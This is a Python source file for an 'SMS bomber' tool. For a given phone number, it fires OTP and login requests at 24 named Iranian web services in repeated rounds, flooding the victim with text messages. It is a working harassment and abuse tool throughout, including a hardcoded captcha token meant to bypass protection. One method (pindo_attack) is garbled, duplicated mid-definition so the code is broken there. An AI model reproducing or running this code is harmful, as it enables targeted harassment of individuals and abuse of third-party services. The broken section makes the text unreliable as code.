import requests, time, uuid

class SMSBomber:
    def __init__(self, phone, timeout=5):
        self.phone = phone
        self.timeout = timeout
        self.services = [
            {"name": "Gharar", "function": self.gharar_attack},
            {"name": "ArzDigital", "function": self.arzdigital_attack},
            {"name": "Filimo", "function": self.filimo_attack},
            {"name": "Basalam", "function": self.basalam_attack},
            {"name": "Filmnet", "function": self.filmnet_attack},
            {"name": "Filimo School", "function": self.filimo_school_attack},
            {"name": "Divar", "function": self.divar_attack},
            {"name": "Tapsi", "function": self.tapsi_attack},
            {"name": "AbarKelas", "function": self.abarkelas_attack},
            {"name": "Torob", "function": self.torob_attack},
            {"name": "Gap", "function": self.gap_attack},
            {"name": "Digikala", "function": self.digikala_attack},
            {"name": "Namava", "function": self.namava_attack},
            {"name": "MrBilit", "function": self.mrbilit_attack},
            {"name": "Jabama", "function": self.jabama_attack},
            {"name": "Appetit", "function": self.appetit_attack},
            {"name": "Karafs", "function": self.karafs_attack},
            {"name": "Pindo", "function": self.pindo_attack},
            {"name": "Azkivam", "function": self.azkivam_attack},
            {"name": "Tamashakhoneh", "function": self.tamashakhoneh_attack},
            {"name": "Behtarino", "function": self.behtarino_attack},
            {"name": "IApps", "function": self.iapps_attack},
            {"name": "Unitech", "function": self.unitech_attack},
            {"name": "Okala", "function": self.okala_attack}
        ]

    def gharar_attack(self):
        try:
            url = "https://gharar.ir/users/phone_number/"
            data = {"phone": self.phone, "termsConfirmed": "true"}
            headers = {
                "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
                "X-Requested-With": "XMLHttpRequest"
            }
            return requests.post(url, headers=headers, data=data, timeout=self.timeout).status_code
        except: return 0

    def arzdigital_attack(self):
        try:
            url = "https://idp.arzdigital.com/account/v1/send-otp-phone"
            payload = {
                "arcaptcha_token": "473337506026102972892018435914",
                "country_code": "+98",
                "phone_no": self.phone,
                "type": "login"
            }
            headers = {
                "Content-Type": "application/json",
                "Origin": "https://accounts.arzdigital.com"
            }
            return requests.post(url, json=payload, headers=headers, timeout=self.timeout).status_code
        except: return 0

    def filimo_attack(self):
        try:
            url = "https://www.filimo.com/api/fa/v1/user/Authenticate/signin_step1"
            payload = {
                "temp_id": "322424",
                "account": self.phone,
                "codepass_type": "otp",
                "guid": "0D815F19-037A-6F0A-74C0-1064282ACA76"
            }
            return requests.post(url, json=payload, headers={"Content-Type": "application/json"}, timeout=self.timeout).status_code
        except: return 0

    def basalam_attack(self):
        try:
            url = "https://auth.basalam.com/captcha/otp-request"
            payload = {
                "mobile": self.phone,
                "client_id": "11",
                "login_by_backup_mobile": False
            }
            return requests.post(url, json=payload, headers={"Content-Type": "application/json"}, timeout=self.timeout).status_code
        except: return 0

    def filmnet_attack(self):
        try:
            url = f"https://filmnet.ir/api-v2/access-token/users/{self.phone}/otp"
            return requests.get(url, headers={"Accept": "application/json"}, timeout=self.timeout).status_code
        except: return 0

    def filimo_school_attack(self):
        try:
            url = "https://app.filimo.school/api/auth/token"
            payload = {
                "phone": self.phone,
                "signup": False,
                "channel": "sms",
                "gtoken": None
            }
            return requests.post(url, json=payload, headers={"Content-Type": "application/json"}, timeout=self.timeout).status_code
        except: return 0

    def divar_attack(self):
        try:
            url = "https://api.divar.ir/v5/auth/authenticate"
            payload = {"phone": self.phone}
            return requests.post(url, json=payload, headers={"Content-Type": "application/json"}, timeout=self.timeout).status_code
        except: return 0

    def tapsi_attack(self):
        try:
            url = "https://accounts-api.tapsi.ir/api/v1/sso-user/auth"
            payload = {
                "phone_number": self.phone,
                "session_id": f"{uuid.uuid4()}--{uuid.uuid4()}",
                "selected_step_key": "PROMPT_FOR_SMS_CODE"
            }
            return requests.post(url, json=payload, headers={"Content-Type": "application/json"}, timeout=self.timeout).status_code
        except: return 0

    def abarkelas_attack(self):
        try:
            url = "https://abarkelas.ir/auth/register/"
            payload = {"phoneNumber": self.phone}
            return requests.post(url, json=payload, headers={"Content-Type": "application/json"}, timeout=self.timeout).status_code
        except: return 0

    def torob_attack(self):
        try:
            url = f"https://api.torob.com/v4/user/phone/send-pin/?phone_number={self.phone}"
            return requests.get(url, timeout=self.timeout).status_code
        except: return 0

    def gap_attack(self):
        try:
            url = f"https://core.gap.im/v1/user/add.json?mobile={self.phone}"
            return requests.get(url, timeout=self.timeout).status_code
        except: return 0

    def digikala_attack(self):
        try:
            url = "https://api.digikala.com/v1/user/authenticate/"
            payload = {
                "backUrl": "/",
                "username": self.phone,
                "otp_call": False,
                "hash": None
            }
            return requests.post(url, json=payload, headers={"Content-Type": "application/json"}, timeout=self.timeout).status_code
        except: return 0

    def namava_attack(self):
        try:
            url = "https://www.namava.ir/api/v1.0/accounts/login/by-otp/request"
            payload = {"UserName": self.phone}
            return requests.post(url, json=payload, headers={"Content-Type": "application/json"}, timeout=self.timeout).status_code
        except: return 0

    def mrbilit_attack(self):
        try:
            url = f"https://auth.mrbilit.ir/api/Token/send?mobile={self.phone}"
            return requests.get(url, timeout=self.timeout).status_code
        except: return 0

    def jabama_attack(self):
        try:
            url = "https://gw.jabama.com/api/v4/account/send-code"
            payload = {"mobile": self.phone}
            return requests.post(url, json=payload, headers={"Content-Type": "application/json"}, timeout=self.timeout).status_code
        except: return 0

    def appetit_attack(self):
        try:
            url = "https://staging.api.appetit.fit/api/v2/login"
            payload = {"mobile": self.phone}
            return requests.post(url, json=payload, headers={"Content-Type": "application/json"}, timeout=self.timeout).status_code
        except: return 0

    def karafs_attack(self):
        try:
            url = "https://v2.karafsapp.com/requestCode"
            payload = {
                "phoneNumber": self.phone,
                "market": "PWA"
            }
            return requests.post(url, json=payload, headers={"Content-Type": "application/json"}, timeout=self.timeout).status_code
        except: return 0

    def pindo_attack(self):
        try:
            url = "https://api.pindo.ir/v1/user/login-register/"
            payload = {"phone": self.phone}
            headers = {def pindo_attack(self):
        try:
            url = "https://api.pindo.ir/v1/user/login-register/"
            payload = {"phone": self.phone}
            headers = {
                "Content-Type": "application/json",
                "Origin": "https://www.pindo.ir"
            }
            return requests.post(url, json=payload, headers=headers, timeout=self.timeout).status_code
        except: return 0

    def azkivam_attack(self):
        try:
            url = "https://api.azkivam.com/auth/login"
            payload = {"mobileNumber": self.phone}
            headers = {
                "Content-Type": "application/json",
                "Origin": "https://azkivam.com"
            }
            return requests.post(url, json=payload, headers=headers, timeout=self.timeout).status_code
        except: return 0

    def tamashakhoneh_attack(self):
        try:
            url_register = "https://api.tamashakhoneh.ir/v4/auth/register"
            url_otp = "https://api.tamashakhoneh.ir/v4/auth/otp"
            headers = {
                "Content-Type": "application/json",
                "Origin": "https://tmk.ir",
                "user_agent": "web-Safari,18.5,direct,4.1.1",
                "x-platform": "0"
            }
            payload = {"mobile": self.phone}
            resp = requests.post(url_register, json=payload, headers=headers, timeout=self.timeout)
            if resp.status_code == 409:
                resp = requests.post(url_otp, json=payload, headers=headers, timeout=self.timeout)
            return resp.status_code
        except: return 0

    def behtarino_attack(self):
        try:
            url = "https://bck.behtarino.com/api/v1/users/jwt_phone_verification/"
            payload = {"phone": self.phone}
            headers = {
                "Content-Type": "application/json",
                "Origin": "https://behtarino.com",
                "site": "behtarino",
                "Accept": "application/json"
            }
            return requests.post(url, json=payload, headers=headers, timeout=self.timeout).status_code
        except: return 0

    def iapps_attack(self):
        try:
            url = "https://api.iapps.ir/accounts/otp/generate"
            headers = {
                "Accept": "application/json",
                "Content-Type": "application/json;charset=UTF-8",
                "Origin": "https://app.iapps.ir",
                "x-browser-name": "Chrome",
                "x-browser-version": "140",
                "x-device": "Desktop, Emulator",
                "x-device-type": "Desktop",
                "x-hardware-vendor": "Unknown",
                "x-platform": "Windows",
                "x-platform-version": "Unknown"
            }
            phone_formatted = f"+98{self.phone[1:]}" if self.phone.startswith('09') else self.phone
            payload = {"phoneNumber": phone_formatted}
            return requests.post(url, headers=headers, json=payload, timeout=self.timeout).status_code
        except: return 0

    def unitech_attack(self):
        try:
            url = "https://api.unitech.ir/api/otp"
            payload = {"cellphone": self.phone}
            headers = {
                "Content-Type": "application/json",
                "Origin": "https://unitech.ir"
            }
            return requests.post(url, json=payload, headers=headers, timeout=self.timeout).status_code
        except: return 0

    def okala_attack(self):
        try:
            url_otp = "https://apigateway.okala.com/api/voyager/C/CustomerAccount/OTPRegister"
            headers_otp = {
                "Accept": "application/json",
                "Content-Type": "application/json",
                "Origin": "https://www.okala.com"
            }
            payload_otp = {
                "mobile": self.phone,
                "confirmTerms": True,
                "notRobot": False,
                "ValidationCodeCreateReason": 5,
                "OtpApp": 0,
                "IsAppOnly": False,
                "deviceTypeCode": 7
            }
            return requests.post(url_otp, headers=headers_otp, json=payload_otp, timeout=self.timeout).status_code
        except: return 0

    def single_attack(self, count=1):
        results = []
        for i in range(count):
            round_result = []
            for service in self.services:
                try:
                    code = service["function"]()
                    status = "✅" if code in [200, 201, 204] else "❌"
                except:
                    status = "❌"
                round_result.append(f"{service['name']}: {status}")
                time.sleep(0.5)
            results.append(round_result)
            if i < count - 1:
                time.sleep(2)
        return results